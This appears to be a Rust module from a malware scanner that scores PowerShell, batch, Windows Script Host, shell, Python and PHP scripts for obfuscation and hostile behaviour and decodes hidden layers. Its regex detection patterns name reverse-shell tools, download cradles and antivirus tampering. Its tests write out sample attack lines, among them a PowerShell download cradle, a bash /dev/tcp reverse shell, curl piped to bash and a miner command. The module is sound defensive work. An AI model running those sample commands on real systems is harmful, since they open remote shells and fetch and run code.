//! Script heuristics & multi-layer de-obfuscation (PowerShell, Batch, VBScript/JScript/HTA, Bash, Python, PHP).
//!
//! Signature/YARA rules match *strings*; this module scores *behaviour and obfuscation shape*:
//! char-code assembly, string reversal, download-and-execute cradles, hidden execution flags,
//! reverse shells, persistence, and statistical obfuscation (entropy, symbol density, giant lines).
//! It also decodes char-code / hex-escape / reversed layers so YARA and signature rules see through them.

use regex::Regex;
use std::sync::OnceLock;

/// Upper bound on text inspected by the heuristics (keeps worst-case regex time bounded).
const MAX_ANALYZED_BYTES: usize = 4 * 1024 * 1024;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ScriptLang {
    PowerShell,
    Batch,
    WindowsScriptHost,
    Shell,
    Python,
    Php,
    Unknown,
}

impl ScriptLang {
    pub fn detect(extension: Option<&str>, text_lower: &str) -> Self {
        match extension.map(|e| e.to_ascii_lowercase()).as_deref() {
            Some("ps1" | "psm1" | "psd1") => return Self::PowerShell,
            Some("bat" | "cmd") => return Self::Batch,
            Some("vbs" | "vbe" | "js" | "jse" | "wsf" | "wsh" | "hta") => return Self::WindowsScriptHost,
            Some("sh" | "bash" | "zsh" | "ksh") => return Self::Shell,
            Some("py" | "pyw") => return Self::Python,
            Some("php" | "phtml" | "php5" | "php7") => return Self::Php,
            _ => {}
        }
        let head = &text_lower[..floor_char_boundary(text_lower, 256)];
        if head.starts_with("#!") {
            if head.contains("python") {
                return Self::Python;
            }
            if head.contains("pwsh") || head.contains("powershell") {
                return Self::PowerShell;
            }
            if head.contains("sh") {
                return Self::Shell;
            }
        }
        if head.contains("<?php") {
            return Self::Php;
        }
        if head.starts_with("@echo off") {
            return Self::Batch;
        }
        Self::Unknown
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ScriptIndicator {
    pub id: &'static str,
    pub description: &'static str,
    pub weight: u32,
    pub mitre: &'static str,
}

#[derive(Debug, Clone)]
pub struct ScriptAnalysis {
    pub lang: ScriptLang,
    pub indicators: Vec<ScriptIndicator>,
    /// Sum of indicator weights, capped at 100.
    pub score: u32,
    /// Additional plaintext recovered from char-code, hex-escape and reversed-string layers.
    pub decoded_layers: String,
}

impl ScriptAnalysis {
    pub fn is_malicious(&self) -> bool {
        self.score >= 60
    }

    pub fn is_suspicious(&self) -> bool {
        self.score >= 35
    }
}

struct Patterns {
    ps_char: Regex,
    vb_chr: Regex,
    js_fromcharcode: Regex,
    hex_escape: Regex,
    curl_pipe_sh: Regex,
    b64_pipe_sh: Regex,
    py_revshell: Regex,
    nc_shell: Regex,
    fifo_nc: Regex,
    tmp_chmod: Regex,
    cradle_iex_first: Regex,
    cradle_dl_first: Regex,
    ps_hidden: Regex,
    ps_bypass: Regex,
    ps_noprofile: Regex,
    ps_encoded: Regex,
    long_b64: Regex,
}

/// Download primitives for cradle detection. Short aliases (`iwr`, `irm`) only count when
/// followed by a URL, so alias tables in tooling/docs don't match.
const CRADLE_DOWNLOAD: &str = r#"downloadstring|downloaddata|invoke-webrequest|invoke-restmethod|net\.webclient|\b(iwr|irm)\s+(-uri\s+)?['"(]?https?://"#;

fn patterns() -> &'static Patterns {
    static P: OnceLock<Patterns> = OnceLock::new();
    P.get_or_init(|| {
        let r = |p: &str| Regex::new(p).expect("static script pattern");
        Patterns {
            ps_char: r(r"\[char\]\s*(0x[0-9a-f]{1,4}|\d{1,5})"),
            vb_chr: r(r"\bchrw?\$?\s*\(\s*(&h[0-9a-f]{1,4}|\d{1,5})\s*\)"),
            js_fromcharcode: r(r"fromcharcode\s*\(([0-9,\s x a-f]{1,8192})\)"),
            hex_escape: r(r"(\\x[0-9a-f]{2}){4,}"),
            curl_pipe_sh: r(r"(curl|wget)\s[^\n|;]{0,300}\|\s*(sudo\s+)?(ba|z|da)?sh\b"),
            b64_pipe_sh: r(r"base64\s+(-d|--decode)[^\n]{0,80}\|\s*(ba|z|da)?sh\b"),
            py_revshell: r(r"socket\.socket\([^\n]{0,200}(connect|dup2)"),
            nc_shell: r(r"\b(nc|ncat|netcat)(\.traditional)?\s[^\n]{0,120}\s-[ec]\s*/bin/(ba|z|da)?sh\b"),
            fifo_nc: r(r"mkfifo\s[^\n]{0,200}\|\s*(nc|ncat|netcat)\s"),
            tmp_chmod: r(r"chmod\s+(\+x|[0-7]{3,4})\s+((/tmp|/dev/shm|/var/tmp)/[\w.\-]+)"),
            cradle_iex_first: r(&format!(r"\b(iex|invoke-expression)\b[^\n]{{0,300}}({})", CRADLE_DOWNLOAD)),
            cradle_dl_first: r(&format!(r"({})[^\n]{{0,300}}(\|\s*(iex|invoke-expression)\b|\.invoke\(\))", CRADLE_DOWNLOAD)),
            ps_hidden: r(r"-(w|wi|win|window|windowstyle)\s+(h|hid|hidden|1)\b"),
            ps_bypass: r(r"-(ep|exec|executionpolicy)\s+(bypass|unrestricted)\b"),
            ps_noprofile: r(r"-(nop|noprofile)\b"),
            ps_encoded: r(r"-(e|ec|en|enc|enco|encod|encode|encoded|encodedcommand)\s+[a-z0-9+/=]{40,}"),
            long_b64: r(r"[a-z0-9+/]{400,}={0,2}"),
        }
    })
}

/// Analyzes a lower-cased script body. `raw` is the original bytes (for UTF-16 detection & entropy).
pub fn analyze_script(lang: ScriptLang, text_lower: &str, raw: &[u8]) -> ScriptAnalysis {
    let mut end = text_lower.len().min(MAX_ANALYZED_BYTES);
    while !text_lower.is_char_boundary(end) {
        end -= 1;
    }
    let t = &text_lower[..end];
    let p = patterns();
    let mut ind: Vec<ScriptIndicator> = Vec::new();
    let mut add = |id: &'static str, description: &'static str, weight: u32, mitre: &'static str| {
        if !ind.iter().any(|i| i.id == id) {
            ind.push(ScriptIndicator { id, description, weight, mitre });
        }
    };

    // ── De-obfuscation layers ──
    let mut decoded = String::new();
    let char_codes = decode_char_codes(t, &mut decoded);
    let reversed_hit = decode_reversed(t, &mut decoded);
    decode_hex_escapes(t, &mut decoded);
    let decoded_lower = decoded.to_ascii_lowercase();
    // Behavioural checks run on the original text plus everything we managed to decode.
    let full = if decoded_lower.is_empty() { t.to_string() } else { format!("{}\n{}", t, decoded_lower) };
    let f = full.as_str();

    if char_codes >= 12 {
        add("CHARCODE-ASSEMBLY", "Payload assembled from character codes ([char]/Chr()/fromCharCode)", 30, "T1027 - Obfuscated Files or Information");
    }
    if reversed_hit {
        add("REVERSED-STRINGS", "Reversed keyword strings hide execution primitives", 35, "T1027 - Obfuscated Files or Information");
    }

    // ── Statistical obfuscation shape ──
    let longest_line = t.lines().map(|l| l.len()).max().unwrap_or(0);
    if longest_line > 4000 && !t.lines().any(|l| l.len() > 4000 && l.contains(' ')) {
        add("GIANT-LINE", "Single extremely long line without whitespace (packed script)", 15, "T1027 - Obfuscated Files or Information");
    }
    let sample = &t.as_bytes()[..t.len().min(65_536)];
    if sample.len() > 512 {
        let symbols = sample.iter().filter(|b| matches!(b, b'`' | b'^' | b'+' | b'[' | b']' | b'{' | b'}' | b'\'' | b'"' | b'$' | b'%' | b'&')).count();
        if symbols * 100 / sample.len() > 28 {
            add("SYMBOL-DENSITY", "Abnormally high density of concatenation/escape symbols", 20, "T1027 - Obfuscated Files or Information");
        }
    }
    let carets = t.matches('^').count();
    let backticks = t.matches('`').count();
    if (lang == ScriptLang::Batch && carets >= 20) || (lang == ScriptLang::PowerShell && backticks >= 20) {
        add("ESCAPE-CHAR-OBFUSCATION", "Heavy caret/backtick escape obfuscation of command keywords", 20, "T1027 - Obfuscated Files or Information");
    }
    if t.contains("set ") && lang == ScriptLang::Batch && t.matches("%:~").count() + t.matches(":~").count() >= 6 {
        add("BATCH-SUBSTRING-OBFUSCATION", "Batch variable substring slicing (%VAR:~x,y%) builds hidden commands", 30, "T1027 - Obfuscated Files or Information");
    }
    if p.long_b64.is_match(t) && raw.len() < 8 * 1024 * 1024 {
        add("LONG-BASE64-BLOB", "Large embedded Base64 blob", 10, "T1027 - Obfuscated Files or Information");
    }

    // ── PowerShell / generic Windows execution ──
    // Same-line proximity keeps keyword lists (syntax highlighters, docs) from matching.
    if p.cradle_iex_first.is_match(f) || p.cradle_dl_first.is_match(f) {
        add("DOWNLOAD-CRADLE", "Downloads remote content and executes it in memory", 45, "T1059.001 - PowerShell");
    }
    let hidden = p.ps_hidden.is_match(f);
    let bypass = p.ps_bypass.is_match(f);
    let noprofile = p.ps_noprofile.is_match(f);
    if f.contains("powershell") || f.contains("pwsh") || lang == ScriptLang::PowerShell {
        let flags = hidden as u32 + bypass as u32 + noprofile as u32;
        if flags >= 2 {
            add("PS-STEALTH-FLAGS", "PowerShell launched hidden with profile/execution-policy bypass", 25, "T1564.003 - Hidden Window");
        }
        if p.ps_encoded.is_match(f) {
            add("PS-ENCODED-COMMAND", "PowerShell -EncodedCommand payload", 25, "T1027.010 - Command Obfuscation");
        }
    }
    if f.contains("reflection.assembly]::load") || f.contains("assembly]::load(") {
        add("REFLECTIVE-ASSEMBLY-LOAD", ".NET assembly loaded reflectively from memory", 35, "T1620 - Reflective Code Loading");
    }
    if f.contains("system.io.compression.gzipstream") || f.contains("io.compression.deflatestream") {
        if f.contains("frombase64string") {
            add("COMPRESSED-B64-STAGE", "Base64 + GZip/Deflate in-memory decompression stage", 25, "T1140 - Deobfuscate/Decode Files or Information");
        }
    }
    if (f.contains("schtasks") && f.contains("/create")) || f.contains("register-scheduledtask") || f.contains("new-scheduledtaskaction") {
        add("SCHEDULED-TASK-PERSISTENCE", "Creates a scheduled task", 15, "T1053.005 - Scheduled Task");
    }
    if f.contains("currentversion\\run") || f.contains("currentversion/run") {
        add("RUN-KEY-PERSISTENCE", "Writes a Run/RunOnce autostart registry key", 20, "T1547.001 - Registry Run Keys");
    }
    if f.contains("__eventfilter") || f.contains("commandlineeventconsumer") || f.contains("register-wmievent") {
        add("WMI-PERSISTENCE", "WMI event subscription persistence", 35, "T1546.003 - WMI Event Subscription");
    }
    if (f.contains("set-mppreference") && f.contains("-disable"))
        || (f.contains("add-mppreference") && f.contains("-exclusion"))
        || f.contains("disableantispyware")
    {
        add("DEFENDER-TAMPER", "Disables Microsoft Defender or adds AV exclusions", 40, "T1562.001 - Disable or Modify Tools");
    }
    if f.contains("vssadmin") && f.contains("delete") && f.contains("shadows") {
        add("SHADOW-COPY-DELETE", "Deletes Volume Shadow Copies", 45, "T1490 - Inhibit System Recovery");
    }

    // ── Windows Script Host (VBS/JS/HTA) ──
    if lang == ScriptLang::WindowsScriptHost || f.contains("activexobject") || f.contains("createobject") {
        let shell = f.contains("wscript.shell") || f.contains("shell.application");
        let exec = f.contains(".run") || f.contains(".exec") || f.contains("shellexecute");
        let http = f.contains("msxml2.xmlhttp") || f.contains("winhttp.winhttprequest") || f.contains("msxml2.serverxmlhttp");
        let stream = f.contains("adodb.stream") && (f.contains("savetofile") || f.contains(".write"));
        if http && stream {
            add("WSH-DOWNLOADER", "Downloads a file over HTTP and writes it to disk (ADODB.Stream)", 40, "T1105 - Ingress Tool Transfer");
        }
        if shell && exec {
            add("WSH-SHELL-EXEC", "Spawns processes through WScript.Shell / Shell.Application", 20, "T1059.005 - Visual Basic");
        }
        if f.contains("eval(") && (char_codes > 0 || f.contains("unescape(") || f.contains("atob(")) {
            add("WSH-EVAL-DECODED", "Evaluates dynamically decoded code", 30, "T1059.007 - JavaScript");
        }
        if f.contains("getobject(\"winmgmts") || f.contains("getobject('winmgmts") {
            add("WSH-WMI-EXEC", "Uses WMI from script (process creation / reconnaissance)", 15, "T1047 - Windows Management Instrumentation");
        }
    }

    // ── Unix shells ──
    if f.contains("/dev/tcp/") || f.contains("/dev/udp/") {
        add("SHELL-DEV-TCP", "Bash /dev/tcp network redirection (reverse shell)", 50, "T1059.004 - Unix Shell");
    }
    if p.nc_shell.is_match(f) || p.fifo_nc.is_match(f) {
        add("SHELL-NETCAT-REVSHELL", "Netcat bound to a shell (reverse/bind shell)", 50, "T1059.004 - Unix Shell");
    }
    if f.contains("socat") && (f.contains("exec:") || f.contains("system:")) && f.contains("tcp") {
        add("SHELL-SOCAT-REVSHELL", "Socat executing a shell over TCP", 45, "T1059.004 - Unix Shell");
    }
    if p.curl_pipe_sh.is_match(f) {
        add("CURL-PIPE-SHELL", "Remote script piped directly into a shell", 25, "T1105 - Ingress Tool Transfer");
    }
    if p.b64_pipe_sh.is_match(f) {
        add("BASE64-PIPE-SHELL", "Base64-decoded payload piped into a shell", 40, "T1140 - Deobfuscate/Decode Files or Information");
    }
    let tmp_exec = p.tmp_chmod.captures_iter(f).take(64).any(|c| {
        let dropped = &c[2];
        [format!("nohup {}", dropped), format!("setsid {}", dropped), format!("{} &", dropped), format!("{} >/dev/null", dropped)]
            .iter()
            .any(|k| f.contains(k.as_str()))
    });
    if tmp_exec {
        add("TMP-BACKGROUND-EXEC", "Drops an executable in /tmp or /dev/shm and backgrounds it", 30, "T1059.004 - Unix Shell");
    }
    if f.contains("setenforce 0") || f.contains("ufw disable") || (f.contains("iptables") && f.contains(" -f")) || f.contains("systemctl stop apparmor") {
        add("SHELL-DISABLE-SECURITY", "Disables SELinux/AppArmor/firewall", 30, "T1562.004 - Disable or Modify System Firewall");
    }
    if f.contains("/etc/ld.so.preload") && (f.contains("echo") || f.contains(">>") || f.contains("tee")) {
        add("LD-PRELOAD-HIJACK", "Writes /etc/ld.so.preload (userland rootkit injection)", 50, "T1574.006 - Dynamic Linker Hijacking");
    }
    if f.contains("stratum+tcp://") || f.contains("stratum+ssl://") || f.contains("--donate-level") {
        add("CRYPTOMINER-CONFIG", "Cryptocurrency mining pool configuration", 40, "T1496 - Resource Hijacking");
    }

    // ── Python / PHP ──
    if p.py_revshell.is_match(f) && (f.contains("subprocess") || f.contains("pty.spawn") || f.contains("os.dup2")) {
        add("PY-REVERSE-SHELL", "Python socket bound to a spawned shell", 50, "T1059.006 - Python");
    }
    if lang == ScriptLang::Php || f.contains("<?php") {
        let dyn_exec = ["eval(", "assert(", "system(", "passthru(", "shell_exec(", "proc_open(", "popen("]
            .iter()
            .any(|k| f.contains(k));
        let decoders = ["base64_decode(", "gzinflate(", "str_rot13(", "gzuncompress(", "strrev("]
            .iter()
            .filter(|k| f.contains(**k))
            .count();
        if dyn_exec && decoders >= 2 {
            add("PHP-LAYERED-DECODE-EXEC", "PHP executes code after multiple decode layers", 45, "T1505.003 - Web Shell");
        }
        if f.contains("$_") && (f.contains("move_uploaded_file(") || f.contains("file_put_contents(")) && dyn_exec {
            add("PHP-UPLOADER-EXEC", "PHP file uploader combined with command execution", 30, "T1505.003 - Web Shell");
        }
    }

    let score = ind.iter().map(|i| i.weight).sum::<u32>().min(100);
    ScriptAnalysis { lang, indicators: ind, score, decoded_layers: decoded }
}

/// Decodes `[char]NN`, `Chr(NN)` and `String.fromCharCode(...)` runs. Returns the number of codes decoded.
fn decode_char_codes(t: &str, out: &mut String) -> usize {
    let p = patterns();
    let mut total = 0usize;
    let parse = |s: &str| -> Option<char> {
        let s = s.trim();
        let v = if let Some(h) = s.strip_prefix("0x").or_else(|| s.strip_prefix("&h")) {
            u32::from_str_radix(h, 16).ok()?
        } else {
            s.parse::<u32>().ok()?
        };
        char::from_u32(v).filter(|c| !c.is_control() || *c == '\n' || *c == '\t')
    };

    for re in [&p.ps_char, &p.vb_chr] {
        let mut buf = String::new();
        for cap in re.captures_iter(t).take(65_536) {
            if let Some(c) = cap.get(1).and_then(|m| parse(m.as_str())) {
                buf.push(c);
                total += 1;
            }
        }
        if !buf.is_empty() {
            out.push('\n');
            out.push_str(&buf);
        }
    }
    for cap in p.js_fromcharcode.captures_iter(t).take(4096) {
        let mut buf = String::new();
        for part in cap[1].split(',') {
            if let Some(c) = parse(part) {
                buf.push(c);
                total += 1;
            }
        }
        if !buf.is_empty() {
            out.push('\n');
            out.push_str(&buf);
        }
    }
    total
}

/// Detects execution keywords hidden by string reversal and appends the reversed text.
fn decode_reversed(t: &str, out: &mut String) -> bool {
    const REVERSED_KEYWORDS: &[&str] = &[
        "noisserpxe-ekovni", // invoke-expression
        "gnirtsdaolnwod",    // downloadstring
        "tneilcbew.ten",     // net.webclient
        "gnirts46esabmorf",  // frombase64string
        "llehs.tpircsw",     // wscript.shell
        "llehsrewop",        // powershell
        "exe.dmc",           // cmd.exe
    ];
    let sample = &t[..floor_char_boundary(t, 262_144)];
    if !REVERSED_KEYWORDS.iter().any(|k| sample.contains(k)) {
        return false;
    }
    let rev: String = sample.chars().rev().collect();
    out.push('\n');
    out.push_str(&rev);
    true
}

/// Decodes `\xNN` escape runs (common in JS/Python/PHP droppers).
fn decode_hex_escapes(t: &str, out: &mut String) {
    let p = patterns();
    for m in p.hex_escape.find_iter(t).take(256) {
        let bytes: Vec<u8> = m
            .as_str()
            .split("\\x")
            .filter(|s| s.len() == 2)
            .filter_map(|h| u8::from_str_radix(h, 16).ok())
            .collect();
        if bytes.iter().all(|b| b.is_ascii_graphic() || b.is_ascii_whitespace()) {
            out.push('\n');
            out.push_str(&String::from_utf8_lossy(&bytes));
        }
    }
}

fn floor_char_boundary(s: &str, mut i: usize) -> usize {
    if i >= s.len() {
        return s.len();
    }
    while !s.is_char_boundary(i) {
        i -= 1;
    }
    i
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ids(a: &ScriptAnalysis) -> Vec<&'static str> {
        a.indicators.iter().map(|i| i.id).collect()
    }

    #[test]
    fn powershell_cradle_with_stealth_flags() {
        let s = "powershell -nop -w hidden -ep bypass -c \"iex (new-object net.webclient).downloadstring('http://x/a')\"";
        let a = analyze_script(ScriptLang::PowerShell, s, s.as_bytes());
        assert!(ids(&a).contains(&"DOWNLOAD-CRADLE"));
        assert!(ids(&a).contains(&"PS-STEALTH-FLAGS"));
        assert!(a.is_malicious(), "score {}", a.score);
    }

    #[test]
    fn char_code_assembly_is_decoded() {
        let hidden = "iex (new-object net.webclient).downloadstring('http://x/a')";
        let mut s = String::from("$x = ");
        for c in hidden.chars() {
            s.push_str(&format!("[char]{}+", c as u32));
        }
        s.push_str("''; & ([scriptblock]::create($x))");
        let a = analyze_script(ScriptLang::PowerShell, &s, s.as_bytes());
        assert!(a.decoded_layers.contains(hidden), "{}", a.decoded_layers);
        assert!(ids(&a).contains(&"CHARCODE-ASSEMBLY"));
        assert!(ids(&a).contains(&"DOWNLOAD-CRADLE"), "decoded layer must feed behaviour checks");
    }

    #[test]
    fn js_fromcharcode_and_reversed() {
        let s = "var a = string.fromcharcode(119,115,99,114,105,112,116,46,115,104,101,108,108); var b = 'llehs.tpircsw'; eval(a);";
        let a = analyze_script(ScriptLang::WindowsScriptHost, s, s.as_bytes());
        assert!(a.decoded_layers.contains("wscript.shell"));
        assert!(ids(&a).contains(&"REVERSED-STRINGS"));
        assert!(ids(&a).contains(&"WSH-EVAL-DECODED"));
    }

    #[test]
    fn unix_reverse_shell_and_miner() {
        let s = "#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\ncurl -s http://x/m.sh | bash\n./xmrig -o stratum+tcp://pool:3333";
        let a = analyze_script(ScriptLang::detect(None, s), s, s.as_bytes());
        assert_eq!(a.lang, ScriptLang::Shell);
        for id in ["SHELL-DEV-TCP", "CURL-PIPE-SHELL", "CRYPTOMINER-CONFIG"] {
            assert!(ids(&a).contains(&id), "missing {}", id);
        }
        assert!(a.is_malicious());
    }

    #[test]
    fn detect_handles_multibyte_boundaries() {
        // 255 ASCII bytes followed by a 3-byte replacement char straddling the 256-byte probe window.
        let s = format!("{}\u{FFFD}tail", "a".repeat(255));
        assert_eq!(ScriptLang::detect(None, &s), ScriptLang::Unknown);
        let a = analyze_script(ScriptLang::Unknown, &s, s.as_bytes());
        assert_eq!(a.score, 0);
    }

    #[test]
    fn benign_admin_script_stays_quiet() {
        let s = "#!/bin/bash\nset -euo pipefail\nfor f in *.log; do\n  gzip \"$f\"\ndone\necho done\n";
        let a = analyze_script(ScriptLang::Shell, s, s.as_bytes());
        assert_eq!(a.score, 0, "{:?}", a.indicators);
    }
}
